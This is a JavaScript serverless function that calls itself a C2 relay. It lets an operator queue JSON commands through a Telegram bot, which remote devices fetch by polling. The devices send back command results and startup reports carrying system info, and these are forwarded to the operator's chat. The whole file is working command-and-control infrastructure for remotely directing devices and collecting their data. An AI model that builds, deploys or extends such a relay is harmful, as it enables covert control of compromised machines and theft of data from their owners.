export async function onRequest(context) {
  const { request, env, params } = context;
  const segments = Array.isArray(params.path) ? params.path : [];
  const sub = "/" + segments.join("/");
  const method = request.method;

  try {
    if (sub === "/telegram/webhook" && method === "POST") return await handleTelegram(request, env);
    if (segments[0] === "pending" && method === "GET") return await handlePending(request, env);
    if (sub === "/result" && method === "POST") return await handleResult(request, env);
    if (sub === "/notify" && method === "POST") return await handleNotify(request, env); // 👈 新增：启动上报
    if (sub === "/heartbeat" && method === "POST") return new Response("ok", { status: 200 });
    return new Response("c2 not found", { status: 404 });
  } catch (e) {
    return new Response(`c2 error: ${e.message}`, { status: 500 });
  }
}

async function handleTelegram(request, env) {
  const incomingSecret = request.headers.get("X-Telegram-Bot-Api-Secret-Token");
  if (env.TELEGRAM_WEBHOOK_SECRET && incomingSecret !== env.TELEGRAM_WEBHOOK_SECRET) {
    return new Response("forbidden", { status: 403 });
  }
  let update;
  try { update = await request.json(); } catch { return new Response("bad json", { status: 400 }); }

  const msg = update.message || update.channel_post;
  if (!msg || typeof msg.text !== "string") return new Response("ok");

  const chatId = msg.chat && msg.chat.id;
  const text = msg.text.trim();
  if (env.TELEGRAM_CHAT_ID && String(chatId) !== String(env.TELEGRAM_CHAT_ID)) return new Response("ok");

  const m = text.match(/^\/send\s+(\S+)\s+([\s\S]+)$/);
  if (!m) {
    await reply(env, chatId, '用法：/send <sessionKey> <JSON>\n示例：/send abc {"module":"sys","method":"info","args":{}}');
    return new Response("ok");
  }

  const sessionKey = m[1];
  let instruction;
  try { instruction = JSON.parse(m[2]); } catch (e) {
    await reply(env, chatId, `JSON 解析失败：${e.message}`);
    return new Response("ok");
  }

  if (!instruction || typeof instruction !== "object" || Array.isArray(instruction)) {
    await reply(env, chatId, "指令必须是 JSON 对象");
    return new Response("ok");
  }
  if (!instruction.id) instruction.id = `tg-${Date.now()}-${Math.random().toString(36).slice(2, 8)}`;
  if (!env.C2_KV) {
    await reply(env, chatId, "服务端未绑定 C2_KV");
    return new Response("ok");
  }

  const pendingKey = `pending:${sessionKey}`;
  const existing = (await env.C2_KV.get(pendingKey, "json")) || [];
  existing.push(instruction);
  await env.C2_KV.put(pendingKey, JSON.stringify(existing), { expirationTtl: 3600 });
  await env.C2_KV.put(`result-target:${instruction.id}`, String(chatId), { expirationTtl: 3600 });

  await reply(env, chatId, `已下发 → ${instruction.id}\n等待设备回传…`);
  return new Response("ok");
}

async function handlePending(request, env) {
  const incomingKey = request.headers.get("X-Session-Key");
  const expected = env.C2_SESSION_KEY || env.SESSION_KEY;
  if (!expected || !incomingKey || incomingKey !== expected) return new Response("forbidden", { status: 403 });
  if (!env.C2_KV) return new Response("kv not bound", { status: 500 });

  const key = `pending:${incomingKey}`;
  const data = await env.C2_KV.get(key, "json");
  if (!Array.isArray(data) || data.length === 0) {
    return new Response("[]", { status: 200, headers: { "content-type": "application/json" } });
  }
  await env.C2_KV.delete(key);
  return new Response(JSON.stringify(data), { status: 200, headers: { "content-type": "application/json" } });
}

async function handleResult(request, env) {
  let body;
  try { body = await request.json(); } catch { return new Response("bad json", { status: 400 }); }
  const { id, session, ok, data } = body || {};
  if (!id) return new Response("missing id", { status: 400 });

  const expected = env.C2_SESSION_KEY || env.SESSION_KEY;
  if (expected && session !== expected) return new Response("forbidden", { status: 403 });
  if (!env.C2_KV) return new Response("kv not bound", { status: 500 });

  const chatId = await env.C2_KV.get(`result-target:${id}`);
  if (chatId) {
    let payload;
    try { payload = JSON.stringify(data, null, 2); } catch { payload = String(data); }
    let text = `${ok ? "✅" : "❌"} ${id}\n\n${payload}`;
    if (text.length > 3800) text = text.slice(0, 3800) + "\n…(truncated)";
    await reply(env, chatId, text);
    await env.C2_KV.delete(`result-target:${id}`);
  }
  return new Response("ok");
}

// 👇 新增：处理设备启动上报
async function handleNotify(request, env) {
  const incomingKey = request.headers.get("X-Session-Key");
  const expected = env.C2_SESSION_KEY || env.SESSION_KEY;
  if (!expected || !incomingKey || incomingKey !== expected) {
    return new Response("forbidden", { status: 403 });
  }
  
  let body;
  try { body = await request.json(); } catch { return new Response("bad json", { status: 400 }); }
  
  const chatId = env.TELEGRAM_CHAT_ID;
  if (chatId) {
    let text = `🚀 **设备启动上线**\n\n`;
    if (body.info) {
      text += JSON.stringify(body.info, null, 2);
    } else {
      text += "设备已成功连接到 C2 中继。";
    }
    await reply(env, chatId, text);
  }
  return new Response("ok");
}

async function reply(env, chatId, text) {
  if (!env.TELEGRAM_BOT_TOKEN || !chatId) return;
  try {
    await fetch(`https://api.telegram.org/bot${env.TELEGRAM_BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ chat_id: chatId, text }),
    });
  } catch {}
}